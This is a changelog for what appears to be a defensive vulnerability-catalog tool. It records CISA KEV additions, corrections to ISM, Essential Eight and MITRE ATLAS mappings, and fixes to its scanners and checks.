CISA marks all four for forensic triage under BOD 26-04. Each entry records the flag and says to check exposed hosts and switches for compromise, not only to patch them.

The kernel entries give the fixed build for each distribution and product line they name, among them Red Hat, SUSE, Debian, Ubuntu, Google Container-Optimized OS and Siemens. Compare a distribution kernel by its package version or image build: a patched distribution kernel can report a `uname -r` version inside the upstream affected range. The kernel TLS entry lists the SUSE Linux Enterprise 15 SP6 and SP7 live patches, which apply the fix without a reboot.

Four entries now include their CVE id in the title, because CISA names these flaws by product and defect class and the same name already covered another record: the new AF_ALG and ebtables entries, and the existing CVE-2014-0196 and CVE-2024-53104 entries whose names they share.

## 0.21.0 — 2026-09-23

Australian ISM citations now name the controls they describe. Most ISM control numbers in the catalog, the framework-gap registry, the skills and the playbooks pointed at a different control from the one the surrounding text described. ISM-1546, which 207 entries cited as the patching control, requires users to be authenticated before they are granted access to a system. ISM-1556, ISM-1559 and ISM-1808 were also cited for obligations they do not contain. Every citation was checked against the OSCAL catalog ASD publishes for ISM release 2026.09.4. Each citation now names the control whose statement matches the claim, or it was removed where no control makes that claim.

Four framework-gap keys are renamed because the control named in the key was wrong. Update saved attestations, policy exceptions and queries that use them:

- `AU-ISM-1546-Cloud-Service-Account` is now `AU-ISM-1685-Cloud-Service-Account`
- `AU-ISM-1556` is now `AU-ISM-1173-Telecom-NMS` for telecom network management. Skills that cited it for update integrity, input validation, event-log protection or database access now cite `AU-ISM-0298`, `AU-ISM-1240`, `AU-ISM-1815` or `AU-ISM-1268`.
- `AU-ISM-1559-IdP` is now `AU-ISM-1685-IdP`
- `ATLAS-AML.T0048` is now `ATLAS-AML.T0010`

`AU-ISM-1546` and `AU-ISM-1808` keep their keys and now describe their real controls: authentication before access, and a vulnerability scanner with a current vulnerability database. Of the 207 entries that cited `AU-ISM-1546`, 193 now cite `AU-Essential-8-Patch` with a statement that names the ISM control for the product's asset class, 12 describe an authentication bypass and keep `AU-ISM-1546`, and 2 describe a supplier compromise. The supply-chain gap recorded under `AU-ISM-1808` moved to a new key, `AU-ISM-1452`. New keys `AU-ISM-0298`, `AU-ISM-1240`, `AU-ISM-1815` and `AU-ISM-1268` cover update integrity, input validation, protection of event logs and need-to-know database access, which skills had cited under unrelated control numbers. Four lessons that used an unregistered Australian key for the wrong control now name the control they describe; the Copy Fail lesson, for example, cited ISM-1623, which covers PowerShell logging.

The Essential Eight patching gap now gives the window for each maturity level. Release 0.20.1 stated a 48-hour window for browsers, office suites, email clients, PDF readers and security products. That window applies only at Maturity Level Three (ISM-1692). At Maturity Levels One and Two the window for those applications is two weeks (ISM-1691), and workstation operating systems get one month (ISM-1695). The 48-hour window at every level covers online services (ISM-1876) and the operating systems of internet-facing servers and network devices (ISM-1877). Patching drivers and firmware is a Maturity Level Three requirement only.

Statements for server software now depend on how the instance is exposed. ASD defines an online service as any service directly accessible over the internet, including one behind a perimeter firewall, so an internet-accessible web application, API, management console or model-serving endpoint falls under ISM-1876 and ISM-1690 at every maturity level: 48 hours from release when the vendor rates the flaw critical or a working exploit exists, and two weeks otherwise. An instance reachable only internally is an other application under ISM-1693, one month from Maturity Level Two. Libraries and model loaders that run inside a user's own process stay under ISM-1693.

Skills that said the ISM has no AI controls, or that its post-quantum guidance is advisory, now cite the controls: the ISM carries controls for AI systems and MCP servers, although none are in the Essential Eight, and ISM-1917 and ISM-2073 require post-quantum support and a transition plan.

A new pre-publish check compares every `ISM-NNNN` citation in the repository, and every `AU-ISM` registry key, with the ISM release pinned in `sources/index.json`. It fails when a citation names a control the release does not contain, or when a registry entry's `control_name` does not begin with the statement of the control its key names. It fetches `ISM_catalog.json` from ASD's `ism-oscal` repository at the pinned tag and caches it under `.cache/upstream/ism/`, and it exits non-zero when it cannot reach the release.

The eight ATLAS entries that carried another technique's name now match ATLAS v2026.09, and the analysis they held moved to the technique it describes:

- AML.T0001 is Search Open AI Vulnerability Analysis.
- AML.T0016 is Obtain Capabilities and AML.T0017 is Develop Capabilities. Citations of AI-assisted exploit development now use AML.T0017, and citations of public AI services used to write phishing, malware or evasion code use AML.T0016.
- The model ontology discovery content that sat under AML.T0017 is now under AML.T0013 (Discover AI Model Ontology), and citations of model exfiltration through the inference API use AML.T0024.
- AML.T0040 is AI Model Inference API Access. Tool and plugin compromise is under AML.T0110 (AI Agent Tool Poisoning), and AI-RAN xApp compromise under AML.T0010.
- AML.T0047 is AI-Enabled Product or Service. System prompt extraction is under AML.T0056.
- AML.T0048 is External Harms. Gradual erosion of model integrity is under AML.T0031.
- AML.T0053 is AI Agent Tool Invocation.
- AML.T0096 is AI Service API. Several skills printed it as "LLM Integration Abuse".

Every sub-technique list in the ATLAS catalog now holds the ids ATLAS publishes for that technique. Fifty-four ids that do not exist upstream were removed, and lists that gave real ids the wrong names were regenerated. Nine CVE entries cited one of these ids for its old meaning. Eight now cite the technique that matches, and the NGINX rewrite-module overflow (CVE-2026-42945) no longer cites an ATLAS technique. The ATLAS currency check records no divergences.

Every ATLAS entry's `tactic` now uses the tactic names ATLAS v2026.09 assigns. Fifteen entries named a tactic ATLAS does not assign to the technique; for example, AML.T0020 (Training Data Poisoning) is Persistence and AML.T0044 (Full AI Model Access) is AI Model Access. Twenty-one entries stored the tactic as a STIX slug such as `ai-attack-staging`, which also carried the name ATLAS replaced with AI Attack Adaptation in 2026.08, and AML.T0012 (Valid Accounts) now includes Lateral Movement. The ATLAS currency check now also fails when an entry lists a tactic the pinned release does not assign to that technique. The ATLAS refresher maps every tactic slug the STIX mirror has used to the tactic's current name, so new rows no longer arrive with `lateral-movement`, `ai-model-access` or `ai-attack-staging`.

`exceptd skill` now lists each skill's current description. Eleven skills showed a stale one cached in the manifest.

## 0.20.1 — 2026-09-22

The catalog holds 1,716 CVEs after 99 additions from CISA KEV. Twenty-eight are from 2021 and twenty-six from 2020, twenty-five carry a 2026 identifier, and the oldest is from 2014. Google accounts for 25, of which 24 are Chrome or Chromium; Microsoft for 13, Cisco for 8 and Citrix for 7. Eighteen carry CISA's ransomware designation, 64 have an obtainable public exploit, 35 need a restart before the fix is running, and two have no vendor fix at all.

Twenty-four of the new entries include their CVE id in the title, and nine entries already in the catalog gained theirs, because CISA names a vulnerability by product and defect class and the same name then covers several records. Five weaknesses the new entries cite are now in the CWE catalog: CWE-96, CWE-131, CWE-178, CWE-497 and CWE-1289.

The Essential Eight patch gap now states what the framework requires. It was recorded as operating-system patching alone, with a description of the maturity timeframes that did not match the ISM, and entries built on it argued that the framework has no fast window or does not reach browsers, edge appliances or email gateways. It covers applications as well as operating systems, and the entry now quotes the ISM control behind each window: 48 hours from release for online services, browsers and their extensions, office suites, email clients, PDF readers, security products and the operating systems of internet-facing servers and network devices when the vendor rates the flaw critical or a working exploit exists, and the longer windows that apply otherwise. The gap it records is the one that survives: every window starts at the vendor's release, so a flaw exploited before a fix ships is open until then at any maturity level. This changes what 1,094 entries citing that control say about Australian patching obligations.

Remediation paths that would have left an operator exposed were corrected while these entries were checked. The Adobe Commerce template-injection entry now names Mage-OS, a distribution carrying the same code, and the release that fixes it, and it separates the Adobe hotfix from the encryption-key rotation that exploitation before the patch makes necessary. The Fortinet path-traversal entry no longer treats one build as closing the set of Fortinet flaws used in the same intrusions: FortiOS 6.0.10, 6.2.4 and 6.4.1 close the credential flaw, while the LDAP impersonation flaw is closed by a configuration change that the vendor documents only for 6.0.3 through 6.2.0, and a firmware upgrade does not enable it on an existing configuration. The DotNetNuke encryption entry names 9.3.1 rather than 9.2.2, whose fix was incomplete and is tracked as a separate CVE. The IBM Data Risk Manager entry states that the fixpack closing the authentication bypass is not cumulative and installs on top of the previous one.

Detection content was widened where an indicator was narrower than the exploit it claims to find. The N-able entry records the vendor's statements that the flaw was exploited in the wild alongside its release-note wording, and names the three log files to hunt in and the request shapes to filter for. The Magento entry lists the implant paths, the skimmer stored in the store's configuration table and the loader domains from the published investigation, and says which log line marks a failed include rather than a successful one.

## 0.20.0 — 2026-09-19

The minimum supported Node.js is now 24.21.0, so `engines.node` reads `>=24.21.0`. Install 24.21.0 before upgrading; npm reports an engines warning on 24.19 and 24.20. Node 24.21.0 includes OpenSSL 3.5.8 and the NSS 3.126 root certificates. Continuous integration, the release workflow, the daily-refresh and ATLAS-currency workflows, the Docker reproduction harness and `.nvmrc` all use 24.21.0, and the harness base image is pinned to the 24.21.0-alpine3.23 manifest digest.

MITRE ATLAS moves to v2026.09, which includes the v2026.08 changes. v2026.08 generalizes three techniques the catalog carries, and each entry now uses the ATLAS name and description: AML.T0072 covers any command-and-control channel rather than only a reverse shell, AML.T0075 covers enterprise resource discovery rather than only cloud services, and AML.T0089 covers enterprise environment discovery rather than only processes. v2026.09 adds eleven techniques and sub-techniques and changes none of the ones the catalog carries.

Six entries used MITRE's pre-2025 machine-learning wording and now use the current names: AML.T0007, AML.T0010, AML.T0018, AML.T0020, AML.T0024 and AML.T0044. ATLAS also widened AML.T0018 from backdooring a model to manipulating the artifact by any means, so its description was replaced rather than reworded. The skills and playbooks that print these labels next to the id now use the same names.

Two skills named the wrong ATLAS release as the one that introduced a technique. `skill-update-loop` now says ATLAS 2025.12 added AML.T0096, and `mlops-security` says ATLAS 2026.06 added AML.T0113, AML.T0114 and AML.T0091.001.

A new pre-publish check compares `data/atlas-ttps.json` against the ATLAS release it pins and fails on any id or name the release does not carry. It fetches the pinned release and caches it under `.cache/upstream/atlas/`. When it cannot reach the release, it exits non-zero. Eight names and 54 sub-technique ids in that file still disagree with the release. They are recorded as known divergences, so the check fails only on new ones, and they are tracked in issue #397.

## 0.19.39 — 2026-09-04

The catalog now holds 1,617 CVEs after 100 additions from CISA KEV, concentrated in 2021 — 47 of them — with 17 each from 2019 and 2020 and the oldest reaching back to 2010. Apple accounts for 23, Apache 12, Microsoft and Cisco 6 each. Twenty-four have CISA's ransomware designation, 62 have an obtainable public exploit, and 51 need a restart before the fix is running.

Twenty-three entries now include their CVE id in the title. CISA names a vulnerability by product and defect class rather than by defect, so "Apple Multiple Products Code Execution Vulnerability" was already the title of two shipped records and would have fitted a third; where a title is shared, the identifier is appended so an operator searching the catalog no longer gets rows they cannot tell apart.

Where a listing has no vendor advisory to cite, the entry says so instead of linking something plausible. Twenty-one advisories were added across fourteen entries, each read rather than inferred — Red Hat errata, an Apache Struts bulletin, Apple's per-platform security notes, a CERT/CC vulnerability note, a vendor release note naming the fixed build. Three of them cite vendor material that describes the flaw, the affected range and the fixed version without printing the CVE number; the entry says which three.

Fourteen entries record a weakness assigned editorially because NVD published none, each naming the mechanism it is based on. Six of the fourteen use a broader classification than the rest, because the vendor publishes nothing finer — Apple describes several of these only as addressed with improved restrictions, and a narrower weakness would assert more than the record supports.

The Log4j entry's remediation no longer offers a mitigation that does nothing on the releases it is offered for. Setting the message-lookup property is an alternative only from 2.10.0 onward; on an affected release older than that the property is read by nothing, so an operator who set it and restarted was left exactly as exposed. Removing the lookup class from the deployed jar works across the whole affected range and is now listed first. The upgrade target has changed too: the entry named three follow-on defects and then told operators to install a release that closes only the first of them.

Four more records misdirected the work they describe. The Accellion FTA command-execution entry said a single build closed the whole exploited chain; it closes two of the four, and the entry now separates this defect's fixed build from the one the joint advisory directs operators to. The Apache 2.4.49 traversal entry told operators to watch for POST requests to a CGI path, while the Metasploit module for it sends a randomly generated method — a rule built from that guidance never fires on it — and every indicator on the entry now names the published exploit it was read from, down to the request paths and the response matcher. A PaperCut host running the emergency build was recorded as running a mitigation with no patch behind it, which is the state its own control reserves for a host that has no build to install; the entry now says the build is a patch and that the vendor still owes a fully tested replacement for it, rather than treating the second fact as cancelling the first. And two scoring notes explained a score their factors no longer produce, one of them still deducting for a live patch the entry had withdrawn.

Detection indicators now say where they came from. On the 62 new entries with an obtainable public exploit, each group of indicators names the template, module or advisory it was read from, with a link, and says outright which items are hunting heuristics rather than artifacts anyone observed — 66% of them cite a source that was fetched and read, against 32% across the rest of the catalog. Reading those sources changed 55 indicators and added 84. The recurring correction is an indicator that named one HTTP method or one fixed path where the published detection rule varies it, which produces a rule that never fires on the exploit it was written for: the Zimbra Autodiscover path is matched case-insensitively because the public module uses a different form, the Struts endpoint indicator no longer names a single action, and three entries now warn against keying on the method at all. Where no source could be reached, the entry says so instead of implying one.

## 0.19.38 — 2026-08-30

A control requirement no longer argues from a premise that does not support it. The GNU InetUtils entry reasoned that because a patch exists and no live-patch path does, both a patch path and a service-disable path are available — which does not follow, since the absence of a live-patch path is not the presence of anything. A service-disable path does exist for that flaw, in CISA's required action, and the entry now says so from the field that carries it. What the two flags actually establish is the state the control exists to name: a fix that cannot be applied without interrupting the service, so the mitigation carries the risk while the patch is pending.

A Chrome entry's attribution note ended with a stray quotation mark and comma — a fragment of the surrounding data format that escaped quoting during a bulk import years ago, leaving the field with an unclosed quotation. The delimiter is removed and the note's content is unchanged.

## 0.19.37 — 2026-08-30

The catalog reaches 1,517 CVEs with 100 additions from CISA KEV, spanning 2002 to 2026 — a third of them predate 2015, because KEV keeps listing defects whose disclosure is old and whose exploitation is current. Microsoft accounts for 33, Adobe 10, Oracle 8. Nineteen carry CISA's ransomware designation, 79 have an obtainable public exploit, and 47 need a restart before the fix is running. Eleven arrived with a remediation window of a week or less.

Twenty-nine entries carry their CVE id in the title. CISA names a vulnerability by product and defect class rather than by defect, so one title covers entries decades apart — "Microsoft Windows Privilege Escalation Vulnerability" already sat on a 2021 record and now also fits a 2002 and a 2004 one. Where a title is shared, the identifier is appended so two entries are no longer indistinguishable in a list.

Two entries record an exploit built with AI assistance rather than found with it. Cisco Talos documents the actor behind the AjaxPro deserialization flaw running PentestGPT to scan web servers and execute proof-of-concept exploits; the kernel container-escape entry rests on OpenAI's own report. Neither is an AI-discovered defect, and the entries say which side of that line they sit on.

Where a KEV listing carries no vendor advisory, the entry says so rather than pointing somewhere plausible. Five of the additions have none to cite: the Nagios XI changelog names a sibling CVE and not the three listed here, WinRAR's only vendor reference is a rolling release-notes page that no longer mentions the defect, and Grandstream's advisory paths do not resolve. Thirteen advisories were attached to the remaining entries, each from the vendor or a coordinating body.

Two entries state a companion defect's identifier that earlier drafts said did not exist. The TrueConf server code-injection flaw is remediated by the same upgrade as a missing-authentication flaw listed the same day, and that companion's deadline is eleven days earlier — an operator reading either entry now gets the deadline that actually binds the host.

## 0.19.36 — 2026-08-28

The catalog describes findings again rather than the process that recorded them. Entries were written from a research bundle of facts, and that bundle's vocabulary reached the shipped prose: 1,691 sentences across 678 records opened with "the packet records", "the packet's affected list" or "packet facts for", naming an artefact no operator has ever seen. They now state the fact directly — "a vendor fix is available and there is no live-patch path" rather than "the packet records a vendor fix as available". Most sit in the control-requirement descriptions and their supporting evidence, with a few in exploitation and complexity notes.

Comparisons that only held inside the run that produced them are gone rather than reworded. A record saying an entry carried "the highest RWEP in this batch" or "the lowest base score of this batch" was ranking it against a set the reader cannot enumerate, so the ranking goes and the standalone claim stays. No replacement comparison was invented in its place.

Where a sentence scoped a negative finding to the moment it was written — "no campaign was attributed during this curation" — the limit is kept and restated about the record: no public report attributes one. Dropping the clause outright would have promoted "nothing was found" to "nothing exists", which is a stronger claim than the evidence supports.

Attack timelines keep their own numbering. The Shai-Hulud worm's four phases and the Moika dependency-confusion campaign's publishing waves describe the attack, and an IKE phase-1 negotiation is where in the protocol a defect sits; all are subject matter and are untouched.

## 0.19.35 — 2026-08-25

A scan that could not read something no longer reports that it found nothing there. The evidence collectors treated an unreadable file the same as an absent one: a credential store over the size cap, a workflow file without read permission, a lockfile that failed to parse all produced the output of a clean scan. A credential store that exists but went unread now reports its indicator as inconclusive rather than a miss, and its artifact as uncaptured with the reason attached. An unparseable Google Cloud credentials file reports the same way, since a parse that failed says nothing about what the file holds. A file read successfully but empty stays a completed scan, because the collector did read it and there was nothing in it — the two cases were previously indistinguishable, and both read as clean.

The same failure closed in the pipeline collector, where it ran deeper. A workflow file too large or unreadable was skipped in silence, and every indicator it would have flipped stayed at miss. Read, parse and directory-walk failures now travel to the operator as warnings — but a warning changes no verdict on its own, so the gap reaches the indicators too: where the workflow or trust-policy inventory is incomplete, the indicators drawn from it report inconclusive rather than a clean miss, the inventory is marked uncaptured, and the readability precondition no longer attests a file the collector could not open. A repository whose one vulnerable workflow was the file that could not be read was previously reported clean.

Release workflows that resolve dependencies at build time are detected for pip, pnpm and Bundler alongside npm and cargo, so a Python or Ruby publisher no longer reads as clean. Each install command is judged on its own flags: a hash-pinned install no longer vouches for an unpinned one elsewhere in the same file, and commands chained on one line or split across lines with a trailing backslash are read as the commands they are. The requirement file is recognised whether it is attached to the short option or separated from it, and an install is not reported when the file it names is itself hash-pinned, since one hashed requirement puts pip into hash-checking mode for all of them. A bare `pnpm install` is no longer reported, because pnpm enforces the frozen lockfile whenever CI is set; only an explicit opt-out is. Bundler's job-wide frozen setting suppresses the finding only when it is switched on — `bundle config set frozen false` named the setting and disabled it, and was read as though it enabled it. A requirement file is resolved against the job's working directory as well as the repository root, so a hash-pinned file in a subdirectory is no longer reported as unpinned; where copies resolve in several directories, every one of them has to be pinned. Findings point at the line their command starts on.

Capping an upstream-catalog refresh now bounds every source. The RFC index, ATLAS and ICS-ATT&CK commands accepted the cap and discarded it, so a run asked to import a bounded batch imported the whole upstream index — and the RFC index is an order of magnitude larger than any other source the refresh reads. The cap bounds new additions only; context fields on rows already curated are still completed. The ICS-ATT&CK refresh also stops importing a cross-listed enterprise technique it cannot assign an ICS tactic to. Those rows arrived with an empty tactic and were counted as missing context by the next audit, so the import spent the gap budget on itself; they are skipped now, and the run reports how many and which.

A mistyped flag on the upstream freshness probe is refused with a non-zero exit instead of being ignored. A misspelled air-gap flag previously left the check running as though nothing had been passed, so a run believed to be offline reached the network.

Diagnostics no longer disappear when output is piped. The catalog validator's enum-mismatch and entry-count-drift messages and the skill linter's help and unknown-argument text were written to a stream the process could exit before draining, which a terminal hid and a CI log collector did not.

A malformed analyze result no longer aborts the closing phase. The evidence bundle, notification deadlines, exception language and downstream chaining are still produced, and the shape problem is reported alongside them naming the part of the result that was wrong. That holds for a single unusable entry among good ones as well as for a malformed result overall: the unusable entries are dropped and counted, the rest still reach the advisory. Catalog scoring validation likewise reports a null or non-object entry and continues through the rest of the catalog rather than stopping at the first one, and asking for the documented gaps behind an attack pattern without supplying a gap catalog returns the same answer an empty one gives instead of raising.

The manifest snapshot gate reports where it used to crash or wave through. A baseline written before a surface field existed ended the run with a stack trace on precisely the case the gate exists to report; it is now recorded as an additive change. A corrupt value where a list belongs stops the gate with the skill and field named, rather than reporting that skill's entire surface as newly added and passing.

## 0.19.34 — 2026-08-23

Comment volume across the shipped JavaScript falls from 16,627 lines to 5,585, against 36,875 lines of code that are byte-for-byte unchanged. What went is the reasoning that produced a line rather than the constraint on it: pull-request references, version histories, "this used to", and module docblocks that toured a file's exports above the exports themselves. What stayed is what the code cannot say for itself — units and nullability on an exported function, the specification clause an emitter satisfies, the trap whose deletion invites a specific dangerous edit, and the cross-file coupling no grep will surface.

Some of it described behavior the code does not have, and those comments are deleted rather than reworded. `readCached` in the prefetch module documented its `source` argument as one of `kev`, `nvd`, `epss`, `ietf` or `github`, where the registry defines `kev`, `nvd`, `epss`, `rfc` and `pins` — a caller following the documentation would ask for two keys that cannot exist and never learn of two that do. The kernel collector claimed a cross-check against `uname -s` that it does not run. A discovery function documented its spill counter under a field name that has never existed.

The technique-reference gate no longer carries an allowlist. Its one entry excused a placeholder identifier inside a comment describing the extraction pattern; that comment is gone, so the exemption is too, and the next placeholder has to be declared rather than inherited.

The diff-coverage gate no longer reads a command-line flag out of wrapped prose. It scans a file whole, so a comment that broke `--attest-ownership` across a line contributed `--attest-` as a flag in its own right; deleting that comment then registered as removing surface a test still covered. A token ending in a hyphen stopped mid-name and is never a flag, and is now excluded.

## 0.19.33 — 2026-08-23

The catalog reaches 1,417 CVEs with 94 additions from CISA KEV, weighted to the years the vendors in question were shipping fastest: 25 from 2017, 18 from 2018, 11 from 2015, and ten each from 2016 and 2019. Cisco accounts for 38, Microsoft 28 and Adobe 12. Sixteen carry CISA's ransomware designation, 42 have an obtainable public exploit, and 61 need a restart before the fix is running — the entries keep that separate from the update being installed, because a remediation record keyed to the deployed version reports a host as done while the pre-patch code is still executing.

Thirty-eight of the additions are Cisco IOS and IOS XE advisories, and most of them publish no fixed-release table. Cisco routes operators to its Software Checker, which answers per image and per train rather than per CVE, so those entries name the Checker and the Cisco bug ID as the lookup key instead of a version number. Where a version boundary does exist it is recorded; where one does not, the entry says so rather than inventing one. The same advisories share bug IDs across CVEs without publishing a per-CVE mapping, and for the nine SNMP entries that means a single configuration change — dropping the MIB view exclusion — reopens all of them at once.

Where sources disagree, the entries carry the disagreement. Microsoft's record for CVE-2019-1297 still rates exploitation less likely while CISA listed it as exploited two and a half years later, and the entry states both rather than resolving them. Cisco's advisory for CVE-2018-0151 has not been revised since 2018 and says its response team is unaware of malicious use, while CISA lists it; the entry scopes its remediation trigger to the KEV listing and records the vendor's position beside it. NVD and Cisco score CVE-2018-0161 differently on attack complexity, and neither publishes the device state that would explain the gap, so both vectors are reported.

Twenty-one entries carry a weakness assigned editorially, and each says so in its attribution along with the reason. Thirteen are CVEs for which NVD published no weakness at all. The other eight are ones where NVD published only CWE-399, a category MITRE prohibits in that position: those name the real weakness the mechanism implies — an unbounded MAC table is a resource-allocation failure, an SNMP walk that pins the CPU is uncontrolled consumption — rather than repeating a classification that resolves to nothing.

Framework-gap statements are written from each CVE's own dates, versions and vendor wording. Claims about what organisations typically do — which patches get deferred, what a monitoring programme usually collects, how much of an estate runs a given configuration — are absent, because none of them could be sourced and each was load-bearing for the conclusion it supported. Where a standard's text carries the argument it is quoted; where the standard could not be reached, the argument rests on something that could.

## 0.19.32 — 2026-08-21

A KEV entry stores four fields from CISA's record and the refresh compared two of them. The listing flag and its date tracked upstream; the remediation deadline and the ransomware designation were written once, at curation, and never looked at again. Both now reconcile on every refresh, on the live path and the cached one alike, which closes a gap that had been widening since the fields were first stored.

The catalog is corrected accordingly. Fifty-one entries carried no ransomware designation where CISA now records one, and forty-three of those had no such field at all — which every consumer reads as a denial rather than as an absence. All 1,167 KEV-listed entries now carry the boolean explicitly, and the catalog validator refuses one that does not, so the field cannot go back to being sometimes-absent. Four entries stated a remediation deadline of twenty-one days after listing where CISA required three or fourteen; that date is rendered into remediation output and regulator notification drafts, so it was telling operators they had time the directive does not give them. Eleven more had no deadline stored at all.

Six entries said in prose that CISA recorded no ransomware association while their own corrected flag said otherwise. An entry that contradicts itself is worse than one that is simply wrong, because the reader cannot tell which half to believe; those sentences now state what the record states.

A designation no longer outlives the listing it came from. When CISA removes a CVE, the refresh already cleared the listing dates but left the ransomware flag standing on a record that no longer exists; it is cleared to unknown rather than to false, since false would assert something upstream is no longer there to say.

`refresh --drift-only` reconciles the entries the catalog already holds and skips discovery of new ones. Discovery imports drafts that still need curation, so correcting stale fields on shipped entries previously meant either taking that work in the same change or leaving the fields stale.

The repository documentation describes the repository again. `ARCHITECTURE.md` carried a CVE schema example — the block a contributor copies — whose `active_exploitation` was a boolean where the schema defines a five-value string, whose factor keys were `ai_assisted` and `live_patch` where the scorer reads `ai_factor` and `live_patch_available`, and whose patch weights were −7 and −5 against the real −15 and −10. It also cited an ISO control under its superseded 2013 numbering, which resolves against nothing. `CONTEXT.md` wrote the RWEP formula with a minus in front of two already-negative weights, turning both mitigating factors into penalties. `MAINTAINERS.md` told a maintainer to commit and push to `main`, which requires a pull request and rejects the push, and restated upstream version pins that had drifted from the catalogs that own them. `SECURITY.md` told reporters not to open a public issue without naming the private advisory channel that is enabled. Counts across all six files now match the data they describe.

Comment volume is down across the scoring engine and the curation modules, with every surviving comment either a contract the signature cannot state or a trap worth naming. No behavior changed.

## 0.19.31 — 2026-08-19

The catalog reaches 1,323 CVEs with 98 additions from CISA KEV, spanning 2005 to 2025 with the weight in the middle years: 15 from 2019, 11 from 2016, 10 each from 2018 and 2020. Microsoft accounts for 29, with Adobe, Cisco, D-Link, Oracle, Apache, Citrix, NETGEAR and VMware behind it. Twenty-four carry CISA's ransomware designation and 76 have an obtainable public exploit.

Fifty-one need a restart before the fix is running, and the entries keep that separate from the update being installed. A browser engine, a kernel extension or a service DLL keeps serving the vulnerable code until the process or the host restarts, so a remediation record keyed to the deployed version reports hosts as done while the pre-patch code executes. For nine of the additions CISA's required action is removal rather than patching, and five have no vendor fix at all; those entries name removal as the remediation instead of describing an upgrade path that does not exist.

Where sources disagree, the entries carry the disagreement. A Metasploit module frames CVE-2013-2551 as an integer overflow while NVD and Microsoft classify it as a use-after-free, and the entry leads with the vendor classification while describing the path the public tooling drives. Where a vendor publishes an unspecified-vulnerability row and nothing more, as Oracle does for CVE-2012-0518, the entry says the mechanism is not on the public record rather than inventing one.

Public-exploit availability is recorded as a finding in both directions, and a negative names the check that produced it: which index was searched, and a public CVE whose entries that same search returns, so a reader can tell a real absence from a broken query. Several entries record a near miss explicitly — a Metasploit module belonging to an adjacent CVE, a write-up with no code, an exploit whose author withheld it.

Framework-gap statements now rest on each CVE's own dates, versions, KB numbers and vendor wording. Claims about what organisations typically do — which patches get deferred, which assets sit outside an inventory, what a monitoring programme usually collects — are gone, because none of them could be sourced and each was load-bearing for the conclusion it supported.

## 0.19.30 — 2026-08-18

Three CISA KEV entries join the catalog, taking it to 1,225. Each of them turns on a question its sources answer differently, which is why they landed a release later than the rest of their set.

The Ubiquiti AirOS command injection (CVE-2010-5330) is recorded as pre-authentication on the vendor's own words — Ubiquiti's advisory says the flaw grants access "without requiring authentication" and describes an HTTP server bug "allowing users to bypass authentication and run commands". The only published exploit reaches the injection from a read-only account, and an entry that treated that as the privilege boundary would tell an operator a radio behind a changed management password is lower priority. It is not: authentication is what the flaw bypasses. The entry also carries the self-propagating worm the same advisory documents, with the artefacts it leaves — a renamed CGI, a persistence script and a startup hook — and the vendor's removal tool, because upgrading firmware stops reinfection without clearing an existing infection.

The Windows User Profile Service escalation (CVE-2022-21919) records a vendor and a catalog that disagree. Microsoft's record still reports the flaw as not exploited while flagging it publicly disclosed with proof-of-concept code; CISA listed it three and a half months later. An operator checking the vendor feed to justify the remediation clock finds public exploit code and no vendor claim of in-the-wild use, so the entry states both rather than resolving them. It also separates the two remediations: the January 2022 rollup fixes it but every affected product is marked restart-required, while the third-party micropatch applies without a reboot and covers a narrower set of builds than the CVE does.

The macOS graphics driver out-of-bounds read (CVE-2022-22674) is scoped to every Mac below the fixed build, not to Intel hardware. Apple names the affected component "Intel Graphics Driver" on macOS Monterey but files the same CVE under the generic "Graphics Drivers" on Big Sur and Catalina — advisories that use the Intel-specific heading for other CVEs on the same page — and Big Sur is the first macOS release that runs on Apple silicon. Nothing Apple published places Apple silicon out of scope, so an estate that excluded those machines on the component name would have left them unpatched against a flaw Apple acknowledged as exploited.

A batch curation run that adds an entry already in the catalog is now refused instead of writing it twice. The apply step splices new members into the catalog file and cannot replace an existing one, so re-running it produced duplicate JSON keys; the parser keeps the last of those, which is the copy already on disk, and the newer entry was discarded while the entry count, the schema check and the orphan scan all still passed. Both the dry run and the write now report the collision and name the entries, so the condition is visible before anything is written.

## 0.19.29 — 2026-08-17

The catalog reaches 1,222 CVEs with 97 additions drawn from CISA KEV, weighted towards the recent end of the backlog: 19 from 2022, 20 from 2021, 18 from 2019, and a long tail back to 2007. Microsoft accounts for 30, Apple 9, Adobe 7 and Google 5, with the rest spread across Cisco, VMware, Kaseya, QNAP, Zyxel, D-Link and the router and storage-appliance vendors whose products dominate the older listings. Twenty carry CISA's ransomware designation and 63 have an obtainable public exploit.

For fourteen of them CISA's required action is not "patch" but "disconnect": the product is end-of-life and the terminal state is removal. Six have no vendor fix at all. Those entries name removal as the remediation rather than describing an upgrade path that does not exist, and where a vendor published nothing the entry cites the distribution or coordinating advisory that did — Ubuntu's for the Debian-specific Redis packaging flaw, Red Hat's for Dirty Pipe, Kaseya's own bulletin for the ConnectWise integration that shipped on its server.

Fifty-seven of the additions need a restart before the fix is running, and the entries separate that from the update being installed. A kernel extension or a graphics driver keeps serving the vulnerable code until the process or the machine restarts, so a remediation record keyed to the deployed version reports hosts as done while the pre-patch code is still executing. Where the restart is the step users defer, the entry says so and tells you to verify against the running build.

Where sources disagree, the entries carry the disagreement rather than choosing the convenient reading. For CVE-2022-26904 Microsoft records the flaw as not exploited while CISA added it to KEV thirteen days later, and the entry states both. NVD's CPE list for CVE-2022-22954 names vRealize Automation 7.6 while VMware's own advisory records it as unaffected, so the entry scopes vRealize Automation out of that CVE and keeps it in scope for CVE-2022-22960. Adobe withdrew Flash Player 11.x for Windows and macOS from its CVE-2015-0313 advisory in February 2015, on the grounds that those builds do not support the affected functionality — and the entry records that the withdrawal does not carry to the Linux line, which Adobe's own patch bulletin and NVD both still place in scope below 11.2.202.442.

Public-exploit availability is recorded as a finding in both directions. A negative is earned by searching Exploit-DB, the Metasploit module tree, the Nuclei templates and public repositories and saying what was checked, because that flag drives a fifth of the priority score. Several entries record a near miss explicitly — a Metasploit module that belongs to an adjacent CVE, a research write-up with no code, an exploit whose author withheld it — so the absence can be re-checked rather than taken on trust.

CWE-193, CWE-281 and CWE-665 join the weakness catalog to carry the off-by-one, permission-preservation and uninitialised-memory entries among these additions, taking it to 236.

## 0.19.28 — 2026-08-16

The project-rules file opens with a table instead of a seven-sentence paragraph. Which assistants load `AGENTS.md` on their own, which take a pointer stub, and which need it added by hand was written as running prose, so the reader had to parse three categories out of one block to find their own tool. The rows carry the same tool names and config paths as before.

Two more places in that file put a procedure where a reader can follow it. The external-data pinning rule listed its five steps inside a paragraph, which is the one rule in the file that has to be executed in order; the steps are now a list. The seven-phase worked example ran all seven phases together in a single block directly below a numbered list of those same phases; it is now seven numbered blocks, in the same order, with every artifact literal unchanged.

